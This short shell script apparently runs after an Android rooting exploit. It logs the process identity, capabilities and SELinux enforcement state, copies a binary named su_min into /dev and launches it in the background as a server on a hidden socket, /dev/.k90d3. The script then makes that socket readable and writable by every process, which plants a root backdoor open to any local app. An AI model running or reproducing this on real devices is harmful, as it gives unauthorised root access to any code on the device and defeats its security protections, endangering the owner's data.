LOG=/dev/p6.log
id > $LOG 2>&1
grep Cap /proc/self/status >> $LOG 2>&1
echo "enforce=$(cat /sys/fs/selinux/enforce)" >> $LOG 2>&1
cp /data/local/tmp/su_min /dev/su_min 2>>$LOG; chmod 755 /dev/su_min
setsid /dev/su_min --serve --sock /dev/.k90d3 >> /dev/k90d3.log 2>&1 &
sleep 3
chmod 666 /dev/.k90d3
ls -l /dev/.k90d3 >> $LOG 2>&1
echo DONE >> $LOG
